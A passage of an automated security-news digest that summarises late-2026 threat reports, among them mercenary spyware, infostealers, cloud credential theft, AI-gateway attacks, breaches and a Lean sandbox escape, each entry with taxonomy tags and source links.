- affected_products: Android
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- affected_products: Android
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
The European Parliament held a debate on the findings from our October report on zero-click mercenary spyware attacks delivered via targeted advertising. The post EU Plenary Debate on AdFection appeared first on The Citizen Lab .
```

#### Full body

```
Date Published December 22, 2026 Topics Targeted Surveillance spyware Share The European Parliament held a debate on the findings from our October report that detailed zero-click mercenary spyware attacks delivered via targeted advertising. Several members of European Parliament (MEPs) called upon the European Union to act on recommendations to regulate the spyware market. Many called for accountability for spyware companies and customers who use mercenary spyware to silence opponents under the guise of minimizing security threats. MEPs also spoke about the privileged access that Israeli companies have to European data through the 2011 EU data protection adequacy decision, calling for the decision to be reconsidered. Watch here More in: Targeted Surveillance LATEST This report documents how the spyware company Candiru appears to have produced a zero-click exploit for WeChat’s Android app. The exploit leverages WeChat’s friend-request flow to gain access to the full privileges of the app. The only action required from the victim was opening WeChat. December 17, 2026 Targeted Surveillance News + Updates → Expert Insights John Scott-Railton Testifies Before the European Parliament DECEMBER 14, 2026 event Swantje Lange Presenting at 40C3 DECEMBER 10, 2026 event Swantje Lange at Black Hat Europe 2026 NOVEMBER 26, 2026
```

#### Corroborating sources (1)

- **Citizen Lab** (threat_research_primary)
  - Title: EU Plenary Debate on AdFection
  - Published: 2026-12-22T19:29:21+00:00
  - Link: https://citizenlab.ca/eu-plenary-debate-on-adfection/
  - Summary: The European Parliament held a debate on the findings from our October report on zero-click mercenary spyware attacks delivered via targeted advertising. The post EU Plenary Debate on AdFection appeared first on The Citizen Lab .

### Cluster 06a43ac2d5 — score 10

- Title: What happens after infection? A look at common C2 communication methods
- Source: Kaspersky Securelist (threat_research_primary)
- Published: 2026-12-28T11:00:16+00:00
- Link: https://securelist.com/tr/how-malware-communicates-with-c2-servers/122579/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Kaspersky experts looked at how malware talks to C2 servers, from common methods to rare ones: proxies, beaconing, LOLC2, and dead drop resolvers. We explain how these methods are used in real attacks and how to detect them with KATA.
```

#### Corroborating sources (1)

- **Kaspersky Securelist** (threat_research_primary)
  - Title: What happens after infection? A look at common C2 communication methods
  - Published: 2026-12-28T11:00:16+00:00
  - Link: https://securelist.com/tr/how-malware-communicates-with-c2-servers/122579/
  - Summary: Kaspersky experts looked at how malware talks to C2 servers, from common methods to rare ones: proxies, beaconing, LOLC2, and dead drop resolvers. We explain how these methods are used in real attacks and how to detect them with KATA.

### Cluster 1d52f78b48 — score 10

- Title: Detecting OS vulnerabilities: the problems we faced and how we solved them in Kaspersky VM
- Source: Kaspersky Securelist (threat_research_primary)
- Published: 2026-12-24T08:00:08+00:00
- Link: https://securelist.com/operation-system-vulnerability-management/122477/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Here's how we built the logic that lets Kaspersky Vulnerability Management detect Windows and Linux vulnerabilities, and the challenges we ran into.
```

#### Corroborating sources (1)

- **Kaspersky Securelist** (threat_research_primary)
  - Title: Detecting OS vulnerabilities: the problems we faced and how we solved them in Kaspersky VM
  - Published: 2026-12-24T08:00:08+00:00
  - Link: https://securelist.com/operation-system-vulnerability-management/122477/
  - Summary: Here's how we built the logic that lets Kaspersky Vulnerability Management detect Windows and Linux vulnerabilities, and the challenges we ran into.

### Cluster c788ce62f3 — score 10

- Title: Cyber Resilience Becomes the Key Measure of Success | 2027 Predictions: Part 3
- Source: LevelBlue (threat_research_primary)
- Published: 2026-12-22T15:00:02+00:00
- Link: https://www.levelblue.com/blogs/levelblue-blog/cyber-resilience-becomes-the-key-measure-of-success-2027-predictions-part-3
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
In the first two installments of our 2027 predictions series ( part 1 , part 2 ), our experts examined how AI is reshaping cybersecurity and how the threat landscape is evolving in response. One theme surfaced repeatedly across those predictions: attacks are accelerating, trust is becoming harder to verify, and operational disruption is emerging as a primary business risk.
```

#### Corroborating sources (1)

- **LevelBlue** (threat_research_primary)
  - Title: Cyber Resilience Becomes the Key Measure of Success | 2027 Predictions: Part 3
  - Published: 2026-12-22T15:00:02+00:00
  - Link: https://www.levelblue.com/blogs/levelblue-blog/cyber-resilience-becomes-the-key-measure-of-success-2027-predictions-part-3
  - Summary: In the first two installments of our 2027 predictions series ( part 1 , part 2 ), our experts examined how AI is reshaping cybersecurity and how the threat landscape is evolving in response. One theme surfaced repeatedly across those predictions: attacks are accelerating, trust is becoming harder to verify, and operational disruption is emerging as a primary business risk.

### Cluster 96ecfebf2a — score 10

- Title: A week in security (December 21 – December 27)
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-28T08:01:00+00:00
- Link: https://www.malwarebytes.com/blog/news/2026/12/a-week-in-security-december-21-december-27-2
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Last week on Malwarebytes Labs: Stay safe!
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: A week in security (December 21 – December 27)
  - Published: 2026-12-28T08:01:00+00:00
  - Link: https://www.malwarebytes.com/blog/news/2026/12/a-week-in-security-december-21-december-27-2
  - Summary: Last week on Malwarebytes Labs: Stay safe!

### Cluster 9f20250e33 — score 10

- Title: Malwarebytes earns top certification in all 6 MRG Effitas tests of 2026
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-24T09:06:11+00:00
- Link: https://www.malwarebytes.com/blog/product/2026/12/malwarebytes-earns-top-certification-in-all-6-mrg-effitas-tests-of-2026
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Malwarebytes Premium Security was the only product to earn Level 1 Certification in every MRG Effitas consumer security assessment this year.
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: Malwarebytes earns top certification in all 6 MRG Effitas tests of 2026
  - Published: 2026-12-24T09:06:11+00:00
  - Link: https://www.malwarebytes.com/blog/product/2026/12/malwarebytes-earns-top-certification-in-all-6-mrg-effitas-tests-of-2026
  - Summary: Malwarebytes Premium Security was the only product to earn Level 1 Certification in every MRG Effitas consumer security assessment this year.

### Cluster de9289a87d — score 10

- Title: Apple fixes exploited iPhone flaw in latest security update
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-23T12:05:48+00:00
- Link: https://www.malwarebytes.com/blog/bugs/2026/12/apple-fixes-exploited-iphone-flaw-in-latest-security-update
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Update now: Apple has released security fixes for iPhone, iPad, Mac, and other devices, including a flaw used in targeted attacks.
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: Apple fixes exploited iPhone flaw in latest security update
  - Published: 2026-12-23T12:05:48+00:00
  - Link: https://www.malwarebytes.com/blog/bugs/2026/12/apple-fixes-exploited-iphone-flaw-in-latest-security-update
  - Summary: Update now: Apple has released security fixes for iPhone, iPad, Mac, and other devices, including a flaw used in targeted attacks.

### Cluster 2646a2eb11 — score 10

- Title: Coinbase customers’ stolen ID details could fuel identity fraud
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-22T13:57:23+00:00
- Link: https://www.malwarebytes.com/blog/data-breaches/2026/12/coinbase-customers-stolen-id-details-could-fuel-identity-fraud
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
A breach at identity verification provider AU10TIX exposed sensitive ID data belonging to Coinbase customers.
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: Coinbase customers’ stolen ID details could fuel identity fraud
  - Published: 2026-12-22T13:57:23+00:00
  - Link: https://www.malwarebytes.com/blog/data-breaches/2026/12/coinbase-customers-stolen-id-details-could-fuel-identity-fraud
  - Summary: A breach at identity verification provider AU10TIX exposed sensitive ID data belonging to Coinbase customers.

### Cluster 5d4618e5b8 — score 10

- Title: Yazio breach exposes deeply personal data of millions of users
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-22T13:24:18+00:00
- Link: https://www.malwarebytes.com/blog/data-breaches/2026/12/yazio-breach-exposes-deeply-personal-data-of-millions-of-users
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
A breach at calorie-tracking app Yazio may have exposed users’ weight, height, dietary goals, and other personal information.
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: Yazio breach exposes deeply personal data of millions of users
  - Published: 2026-12-22T13:24:18+00:00
  - Link: https://www.malwarebytes.com/blog/data-breaches/2026/12/yazio-breach-exposes-deeply-personal-data-of-millions-of-users
  - Summary: A breach at calorie-tracking app Yazio may have exposed users’ weight, height, dietary goals, and other personal information.

### Cluster c1b20928a4 — score 10

- Title: Cloverworm: North Korean APT uses AI to Help Compromise More Than 1,900 Crypto and Financial Victims
- Source: Symantec Threat Intelligence (Broadcom) (threat_research_primary)
- Published: 2026-12-22T18:34:39+00:00
- Link: https://www.security.com/threat-intelligence/cloverworm-crypto-north-korea-ai
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: apt_espionage
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: apt_espionage
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Victims targeted in campaign that used fake Teams and Zoom invites included senior executives at crypto and finance firms and employees of cryptocurrency exchanges, with nearly two terabytes of data stolen. Legitimate, commercial AI tools were used extensively by the attackers to assist their operations and to profile victims for follow-up attacks.
```

#### Corroborating sources (1)

- **Symantec Threat Intelligence (Broadcom)** (threat_research_primary)
  - Title: Cloverworm: North Korean APT uses AI to Help Compromise More Than 1,900 Crypto and Financial Victims
  - Published: 2026-12-22T18:34:39+00:00
  - Link: https://www.security.com/threat-intelligence/cloverworm-crypto-north-korea-ai
  - Summary: Victims targeted in campaign that used fake Teams and Zoom invites included senior executives at crypto and finance firms and employees of cryptocurrency exchanges, with nearly two terabytes of data stolen. Legitimate, commercial AI tools were used extensively by the attackers to assist their operations and to profile victims for follow-up attacks.

### Cluster f5e6fb4040 — score 10

- Title: 72 Exposed Servers, AI Attack Frameworks and a Focus on Southeast Asian Finance
- Source: Silent Push (threat_research_primary)
- Published: 2026-12-23T18:20:54+00:00
- Link: https://www.silentpush.com/blog/ai-offensive-frameworks-southeast-asia-payments-recon/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Key takeaways Organizations in these sectors should review web and API logs for methodical per-host … The post 72 Exposed Servers, AI Attack Frameworks and a Focus on Southeast Asian Finance appeared first on Silent Push .
```

#### Corroborating sources (1)

- **Silent Push** (threat_research_primary)
  - Title: 72 Exposed Servers, AI Attack Frameworks and a Focus on Southeast Asian Finance
  - Published: 2026-12-23T18:20:54+00:00
  - Link: https://www.silentpush.com/blog/ai-offensive-frameworks-southeast-asia-payments-recon/
  - Summary: Key takeaways Organizations in these sectors should review web and API logs for methodical per-host … The post 72 Exposed Servers, AI Attack Frameworks and a Focus on Southeast Asian Finance appeared first on Silent Push .

### Cluster 356ad9daf1 — score 10

- Title: AI Is Changing Attack Methods; Damage Is Spreading to the Cloud
- Source: ASEC Blog - AhnLab (threat_research_primary)
- Published: 2026-12-27T15:00:00+00:00
- Link: https://asec.ahnlab.com/en/97374/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: credential_theft
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: credential_theft
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Summary As AI-powered cyberattacks become more prevalent, there has been an increase in cases of cyberattack damage exacerbated by credential theft. In the identified cases, threat actors stole the system’s cloud credentials through externally exposed services. They then used legitimate APIs provided by CSPs to explore and manipulate the infrastructure, ultimately leading to the exfiltration […]
```

#### Corroborating sources (1)

- **ASEC Blog - AhnLab** (threat_research_primary)
  - Title: AI Is Changing Attack Methods; Damage Is Spreading to the Cloud
  - Published: 2026-12-27T15:00:00+00:00
  - Link: https://asec.ahnlab.com/en/97374/
  - Summary: Summary As AI-powered cyberattacks become more prevalent, there has been an increase in cases of cyberattack damage exacerbated by credential theft. In the identified cases, threat actors stole the system’s cloud credentials through externally exposed services. They then used legitimate APIs provided by CSPs to explore and manipulate the infrastructure, ultimately leading to the exfiltration […]

### Cluster c00a67cd03 — score 10

- Title: November 2026 Infostealer Trend Report
- Source: ASEC Blog - AhnLab (threat_research_primary)
- Published: 2026-12-22T15:00:00+00:00
- Link: https://asec.ahnlab.com/en/97437/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: credential_theft
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: credential_theft
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Contents This report compiles statistics and case studies—including distribution channels, the number of Infostealers, the number of detections, and the companies disguised to appear as if they were the target—for new Infostealers collected over the course of November 2026. ASEC (AhnLab SEcurity intelligence Center (ASEC) conducted this analysis based on samples obtained through its Automated […]
```

#### Corroborating sources (1)

- **ASEC Blog - AhnLab** (threat_research_primary)
  - Title: November 2026 Infostealer Trend Report
  - Published: 2026-12-22T15:00:00+00:00
  - Link: https://asec.ahnlab.com/en/97437/
  - Summary: Contents This report compiles statistics and case studies—including distribution channels, the number of Infostealers, the number of detections, and the companies disguised to appear as if they were the target—for new Infostealers collected over the course of November 2026. ASEC (AhnLab SEcurity intelligence Center (ASEC) conducted this analysis based on samples obtained through its Automated […]

### Cluster ae523c65cb — score 10

- Title: ANY.RUN in 2026: Key Milestones in Building More Efficient SOC Workflows
- Source: ANY.RUN (threat_research_primary)
- Published: 2026-12-23T09:02:20+00:00
- Link: https://any.run/cybersecurity-blog/anyrun-2026-year-in-review/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
ANY.RUN turned 10 this year, and what a year it has been! 2026 was packed with exciting product releases, new partnerships, large-scale events, and groundbreaking research. It was also a year of bringing malware analysis and threat intelligence closer together to support security teams across more stages of their daily operations. Let’s look back at […] The post ANY.RUN in 2026: Key Milestones in Building More Efficient SOC Workflows appeared first on ANY.RUN's Cybersecurity Blog .
```

#### Corroborating sources (1)

- **ANY.RUN** (threat_research_primary)
  - Title: ANY.RUN in 2026: Key Milestones in Building More Efficient SOC Workflows
  - Published: 2026-12-23T09:02:20+00:00
  - Link: https://any.run/cybersecurity-blog/anyrun-2026-year-in-review/
  - Summary: ANY.RUN turned 10 this year, and what a year it has been! 2026 was packed with exciting product releases, new partnerships, large-scale events, and groundbreaking research. It was also a year of bringing malware analysis and threat intelligence closer together to support security teams across more stages of their daily operations. Let’s look back at […] The post ANY.RUN in 2026: Key Milestones in Building More Efficient SOC Workflows appeared first on ANY.RUN's Cybersecurity Blog .

### Cluster 93e1ac1465 — score 10

- Title: Escaping the Lean web editor's sandbox
- Source: Trail of Bits (offensive_vulnerability_research)
- Published: 2026-12-22T12:00:00+00:00
- Link: https://blog.trailofbits.com/2026/12/22/escaping-the-lean-web-editors-sandbox/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: OpenAI/ChatGPT

#### Cluster taxonomy (union across members)
- affected_products: OpenAI/ChatGPT
- content_type: news_report
- confidence_tier: tier_1_offensive_research

#### Primary article taxonomy
- affected_products: OpenAI/ChatGPT
- content_type: news_report
- confidence_tier: tier_1_offensive_research

#### Summary

```
We found a sandbox escape bug in Lean’s web editor that allows one user’s session to read messages created in another user’s session, breaking the editor’s intended isolation. The issue was caused by a missing flag in the editor’s sandbox configuration, which affected the interprocess communication (IPC) message queue. Lean fixed the bug last month by adding --unshare-ipc to the web editor’s Bubblewrap configuration, giving each sandbox its own IPC namespace. If your team uses Lean or shares it with other systems that run untrusted code on shared infrastructure, define what sandboxed sessions are allowed to share and test whether they can access private resources. We discovered this bug during a one-week Patch the Planet campaign for the Lean Focused Research Organization (FRO), using OpenAI’s GPT-5.6 Sol (via Daybreak Blue) and GPT-5.6 Cyber (via Daybreak Red) to find bugs in Lean 4 and its associated infrastructure. The campaign yielded other bugs, too, including some affecting Lean’
```

#### Corroborating sources (1)

- **Trail of Bits** (offensive_vulnerability_research)
  - Title: Escaping the Lean web editor's sandbox
  - Published: 2026-12-22T12:00:00+00:00
  - Link: https://blog.trailofbits.com/2026/12/22/escaping-the-lean-web-editors-sandbox/
  - Summary: We found a sandbox escape bug in Lean’s web editor that allows one user’s session to read messages created in another user’s session, breaking the editor’s intended isolation. The issue was caused by a missing flag in the editor’s sandbox configuration, which affected the interprocess communication (IPC) message queue. Lean fixed the bug last month by adding --unshare-ipc to the web editor’s Bubblewrap configuration, giving each sandbox its own IPC namespace. If your team uses Lean or shares it with other systems that run untrusted code on shared infrastructure, define what sandboxed sessions are allowed to share and test whether they can access private resources. We discovered this bug during a one-week Patch the Planet campaign for the Lean Focused Research Organization (FRO), using OpenAI’s GPT-5.6 Sol (via Daybreak Blue) and GPT-5.6 Cyber (via Daybreak Red) to find bugs in Lean 4 and its associated infrastructure. The campaign yielded other bugs, too, including some affecting Lean’

### Cluster 5e82847efe — score 10

- Title: 🚩Mooncrack Campaign Targets AI Gateways to Steal API Keys and Compromise Cloud Accounts
- Source: Security Risk Advisors (detection_response_operations)
- Published: 2026-12-29T02:09:36+00:00
- Link: https://www.security.com/threat-intelligence/mooncrack-ai-gateway-credential-theft
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_2_operator

#### Summary

```
Summary: On December 17, 2026, Symantec researchers disclosed a campaign dubbed Mooncrack targeting internet-facing LiteLLM proxies and Model Context Protocol (MCP) interfaces in an apparent attempt to steal AI service credentials and gain unauthorized access to cloud environments. Between October 10 and 16, researchers recorded 267 requests originating from a single IP address (192.255.229[.]92) targeting […] The post 🚩Mooncrack Campaign Targets AI Gateways to Steal API Keys and Compromise Cloud Accounts appeared first on Security Risk Advisors .
```

#### Corroborating sources (1)

- **Security Risk Advisors** (detection_response_operations)
  - Title: 🚩Mooncrack Campaign Targets AI Gateways to Steal API Keys and Compromise Cloud Accounts
  - Published: 2026-12-29T02:09:36+00:00
  - Link: https://www.security.com/threat-intelligence/mooncrack-ai-gateway-credential-theft
  - Summary: Summary: On December 17, 2026, Symantec researchers disclosed a campaign dubbed Mooncrack targeting internet-facing LiteLLM proxies and Model Context Protocol (MCP) interfaces in an apparent attempt to steal AI service credentials and gain unauthorized access to cloud environments. Between October 10 and 16, researchers recorded 267 requests originating from a single IP address (192.255.229[.]92) targeting […] The post 🚩Mooncrack Campaign Targets AI Gateways to Steal API Keys and Compromise Cloud Accounts appeared first on Security Risk Advisors .

### Cluster 4404701bce — score 10

- Title: 2027 Cybercrime Report
- Source: Huntress (detection_response_operations)
- Published: 2026-12-29T05:00:00+00:00
- Link: https://www.huntress.com/blog/cybercrime-trends-2027
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_2_operator

#### Summary

```
New Huntress survey data shows nearly 1 in 5 organizations saw attacks on their AI infrastructure this year. Discover 9 cybercrime trends shaping 2027.
```

#### Corroborating sources (1)

- **Huntress** (detection_response_operations)
  - Title: 2027 Cybercrime Report
  - Published: 2026-12-29T05:00:00+00:00
  - Link: https://www.huntress.com/blog/cybercrime-trends-2027
  - Summary: New Huntress survey data shows nearly 1 in 5 organizations saw attacks on their AI infrastructure this year. Discover 9 cybercrime trends shaping 2027.

### Cluster d591cc6f3f — score 10

- Title: Citrix Cloud Service Hacked via Known Apache Vulnerability
- Source: SecurityWeek (cyber_news_breach_reporting)
- Published: 2026-12-29T10:50:00+00:00
- Link: https://www.securityweek.com/citrix-cloud-service-hacked-via-known-apache-vulnerability/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: vulnerability_disclosure
- confidence_tier: tier_4_news

#### Primary article taxonomy
- content_type: vulnerability_disclosure
- confidence_tier: tier_4_news

#### Summary

```
An attacker exploited an Apache Axis flaw in Citrix’s Endpoint Management cloud service, stealing customer data. The post Citrix Cloud Service Hacked via Known Apache Vulnerability appeared first on SecurityWeek .
```

#### Corroborating sources (1)

- **SecurityWeek** (cyber_news_breach_reporting)
  - Title: Citrix Cloud Service Hacked via Known Apache Vulnerability
  - Published: 2026-12-29T10:50:00+00:00
  - Link: https://www.securityweek.com/citrix-cloud-service-hacked-via-known-apache-vulnerability/
  - Summary: An attacker exploited an Apache Axis flaw in Citrix’s Endpoint Management cloud service, stealing customer data. The post Citrix Cloud Service Hacked via Known Apache Vulnerability appeared first on SecurityWeek .

### Cluster a08ce80659 — score 10

- Title: HaloPSA Zero-Day Halo2Shell Exploited One Day After Disclosure
- Source: SecurityWeek (cyber_news_breach_reporting)
- Published: 2026-12-29T10:25:43+00:00
- Link: https://www.securityweek.com/halopsa-zero-day-halo2shell-exploited-one-day-after-disclosure/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- urgency_signals: zero_day
- content_type: news_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- threat_categories: zero_day
- urgency_signals: zero_day
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
Halo has patched all hosted instances, but threat actors are targeting self-hosted deployments. The post HaloPSA Zero-Day Halo2Shell Exploited One Day After Disclosure appeared first on SecurityWeek .
```

#### Corroborating sources (1)

- **SecurityWeek** (cyber_news_breach_reporting)
  - Title: HaloPSA Zero-Day Halo2Shell Exploited One Day After Disclosure
  - Published: 2026-12-29T10:25:43+00:00
  - Link: https://www.securityweek.com/halopsa-zero-day-halo2shell-exploited-one-day-after-disclosure/
  - Summary: Halo has patched all hosted instances, but threat actors are targeting self-hosted deployments. The post HaloPSA Zero-Day Halo2Shell Exploited One Day After Disclosure appeared first on SecurityWeek .

### Cluster 05cb12fb69 — score 10

- Title: Hackers Steal Cloud Keys From Exposed Servers to Access and Leak Company Data
- Source: GBHackers (cyber_news_breach_reporting)
- Published: 2026-12-29T05:04:30+00:00
- Link: https://gbhackers.com/cloud-credential-theft/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: incident_report
- confidence_tier: tier_4_news

#### Primary article taxonomy
- content_type: incident_report
- confidence_tier: tier_4_news

#### Summary

```
Threat actors are compromising internet-facing servers, taking the cloud credentials stored on them, and using legitimate provider APIs to map infrastructure and exfiltrate internal data. Some of these intrusions show signs of AI-assisted automation, and the whole sequence often unfolds within days. Analysts describe a consistent sequence. Attackers exploit a vulnerability in an exposed service, […] The post Hackers Steal Cloud Keys From Exposed Servers to Access and Leak Company Data appeared first on GBHackers Security | #1 Globally Trusted Cyber Security News Platform .
```

#### Corroborating sources (1)

- **GBHackers** (cyber_news_breach_reporting)
  - Title: Hackers Steal Cloud Keys From Exposed Servers to Access and Leak Company Data
  - Published: 2026-12-29T05:04:30+00:00
  - Link: https://gbhackers.com/cloud-credential-theft/
  - Summary: Threat actors are compromising internet-facing servers, taking the cloud credentials stored on them, and using legitimate provider APIs to map infrastructure and exfiltrate internal data. Some of these intrusions show signs of AI-assisted automation, and the whole sequence often unfolds within days. Analysts describe a consistent sequence. Attackers exploit a vulnerability in an exposed service, […] The post Hackers Steal Cloud Keys From Exposed Servers to Access and Leak Company Data appeared first on GBHackers Security | #1 Globally Trusted Cyber Security News Platform .

### Cluster 7f424b391a — score 10

- Title: Hugging Face's Commit History Exposed an Attacker's AI Infrastructure Testing Lab
- Source: JFrog (software_supply_chain)
- Published: 2026-12-23T00:00:00+00:00
- Link: https://research.jfrog.com/post/hf-commit-history-exposed-an-attackers-ai-infrastructure-testing-lab/
- Fetch status: not_attempted
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Summary

```
Malicious LoRA Models on Hugging Face Target AI Infrastructure with Pickle RCE and SSRF Probes.
```

#### Corroborating sources (1)

- **JFrog** (software_supply_chain)
  - Title: Hugging Face's Commit History Exposed an Attacker's AI Infrastructure Testing Lab
  - Published: 2026-12-23T00:00:00+00:00
  - Link: https://research.jfrog.com/post/hf-commit-history-exposed-an-attackers-ai-infrastructure-testing-lab/
  - Summary: Malicious LoRA Models on Hugging Face Target AI Infrastructure with Pickle RCE and SSRF Probes.
